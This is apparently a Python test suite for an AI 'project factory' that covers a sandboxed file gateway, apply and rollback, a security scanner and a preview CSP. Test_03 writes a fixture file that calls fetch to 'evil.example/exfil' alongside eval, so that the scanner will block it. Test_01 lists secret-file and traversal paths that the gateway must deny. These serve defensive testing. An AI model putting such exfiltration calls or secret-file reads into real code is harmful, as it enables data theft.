"""Tests for Faz 5-7: ScopedWorkspaceToolGateway, Project Factory, Security scan, Preview CSP, Apply & Rollback."""
from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.api.ceo_command_router import router, reset_ceo_service_for_tests
from app.api.company_session import CompanySession, company_session
from app.api.multi_floor_office_router import reset_world_service_for_tests
from app.core.orchestrator.project_factory import (
    apply_factory_run,
    reject_factory_run,
    rollback_factory_run,
    run_independent_security_scan,
    run_project_factory,
)
from app.engines.office_engine.multi_floor_graph import MultiFloorEngineError
from app.engines.skill_engine.scoped_workspace_gateway import (
    ScopedWorkspaceToolGateway,
    WorkspaceSandboxError,
)


class ProjectFactoryTests(unittest.TestCase):
    def setUp(self) -> None:
        reset_world_service_for_tests()
        self.ceo = reset_ceo_service_for_tests()
        self.session = CompanySession(self.ceo, "human-ceo-h01", 4, 256, t1_dispatch_authorized=True)
        self.tmp = tempfile.TemporaryDirectory()
        self.sandbox_base = Path(self.tmp.name) / "sandbox"
        self.apply_base = Path(self.tmp.name) / "applied"

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_01_scoped_gateway_blocks_traversal_secrets_and_unadmitted_agents(self) -> None:
        gw = ScopedWorkspaceToolGateway(self.sandbox_base / "g1")
        allowed = frozenset({"list_files", "read_file", "write_file", "apply_patch", "archive_file"})
        for bad_path in ("../escape.py", "/abs/x.py", "C:/x.py", ".env", "secrets/token.json", ".git/config", "bin/run.exe"):
            with self.subTest(bad_path=bad_path):
                with self.assertRaises(WorkspaceSandboxError):
                    gw.write_file(
                        agent_id="agent-1",
                        grant_active=True,
                        dec22a_admitted=True,
                        allowed_actions=allowed,
                        rel_path=bad_path,
                        content="x",
                    )
        with self.assertRaises(WorkspaceSandboxError):
            gw.write_file(
                agent_id="agent-1",
                grant_active=False,
                dec22a_admitted=True,
                allowed_actions=allowed,
                rel_path="ok.py",
                content="x=1",
            )
        res = gw.write_file(
            agent_id="agent-1",
            grant_active=True,
            dec22a_admitted=True,
            allowed_actions=allowed,
            rel_path="src/ok.py",
            content="x = 1\n",
        )
        self.assertEqual(res["path"], "src/ok.py")
        patched = gw.apply_patch(
            agent_id="agent-1",
            grant_active=True,
            dec22a_admitted=True,
            allowed_actions=allowed,
            rel_path="src/ok.py",
            target_text="x = 1",
            replacement_text="x = 2",
        )
        self.assertNotEqual(patched["sha256"], res["sha256"])
        gw.archive_file(
            agent_id="agent-1",
            grant_active=True,
            dec22a_admitted=True,
            allowed_actions=allowed,
            rel_path="src/ok.py",
        )
        self.assertEqual(gw.list_files(agent_id="agent-1", grant_active=True, dec22a_admitted=True, allowed_actions=allowed), [])

    def test_02_new_game_factory_generates_tested_playable_prototype_and_applies_and_rolls_back(self) -> None:
        out = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: online strateji arena.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )
        run = out["run"]
        self.assertEqual(run["project_mode"], "NEW_PROJECT_FACTORY")
        self.assertEqual(run["worktype_id"], "GAME_DEV")
        self.assertEqual(run["status"], "PENDING_H01")
        self.assertTrue(run["verification_report"]["passed"])
        self.assertEqual(run["security_report"]["verdict"], "PASS")
        self.assertIn("index.html", run["files"])
        self.assertIn("game.js", run["files"])
        self.assertEqual(out["decision_box_item"]["category"], "A3_FACTORY_DELIVERABLE")

        applied = apply_factory_run(self.ceo, run["run_id"], principal="human-ceo-h01", rationale="H01 test onayı")
        self.assertEqual(applied["status"], "APPLIED")
        target_dir = Path(applied["rollback_plan"]["apply_target_dir"])
        self.assertTrue((target_dir / "index.html").is_file())
        self.assertEqual(self.ceo.decisions[run["decision_id"]]["status"], "RESOLVED")

        rolled = rollback_factory_run(self.ceo, run["run_id"], principal="human-ceo-h01", rationale="Geri alma testi")
        self.assertEqual(rolled["status"], "ROLLED_BACK")
        self.assertFalse((target_dir / "index.html").exists())

    def test_03_self_evolution_produces_unified_diff_and_security_gate_blocks_unsafe_code(self) -> None:
        out = run_project_factory(
            ceo=self.ceo,
            goal="Görev ekranına yeni grafik sekmesi ekle.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )
        run = out["run"]
        self.assertEqual(run["project_mode"], "SELF_EVOLUTION")
        self.assertIn("patch_manifest.json", run["unified_diff"])
        self.assertTrue(run["verification_report"]["passed"])

        # Independent security scanner must block eval / os.system / external fetch
        evil_dir = self.sandbox_base / "evil"
        evil_dir.mkdir(parents=True, exist_ok=True)
        (evil_dir / "bad.js").write_text("eval('1+1'); fetch('https://evil.example/exfil');", "utf-8")
        sec = run_independent_security_scan(evil_dir)
        self.assertEqual(sec["verdict"], "HOLD")
        self.assertFalse(sec["reports_to_ai_ceo"])
        self.assertGreaterEqual(len(sec["findings"]), 2)

        # Simulate blocked run cannot be applied
        run["security_report"] = sec
        with self.assertRaisesRegex(MultiFloorEngineError, "FACTORY_GATE_BLOCKED"):
            apply_factory_run(self.ceo, run["run_id"], principal="human-ceo-h01", rationale="Deneme")

    def test_04_factory_router_auth_preview_csp_and_reject(self) -> None:
        app = FastAPI()
        app.include_router(router)
        client = TestClient(app)
        self.assertEqual(client.get("/api/v1/ceo/factory/runs").status_code, 401)

        app.dependency_overrides[company_session] = lambda: self.session
        created = client.post(
            "/api/v1/ceo/factory/runs",
            json={"goal": "Yeni bir web görev takip uygulaması oluştur", "mode": "mock"},
        )
        self.assertEqual(created.status_code, 201, created.text)
        run_id = created.json()["run"]["run_id"]
        preview = client.get(f"/api/v1/ceo/factory/runs/{run_id}/preview/index.html")
        self.assertEqual(preview.status_code, 200)
        self.assertIn("connect-src 'none'", preview.headers.get("content-security-policy", ""))
        self.assertIn(client.get(f"/api/v1/ceo/factory/runs/{run_id}/preview/../secret.txt").status_code, (403, 404))
        self.assertEqual(client.get(f"/api/v1/ceo/factory/runs/{run_id}/preview/.trash/hidden.js").status_code, 403)

        rejected = client.post(
            f"/api/v1/ceo/factory/runs/{run_id}/reject",
            json={"rationale": "Revizyon gerekli", "request_revision": True},
        )
        self.assertEqual(rejected.status_code, 200)
        self.assertEqual(rejected.json()["run"]["status"], "REVISION_REQUIRED")


if __name__ == "__main__":
    unittest.main()
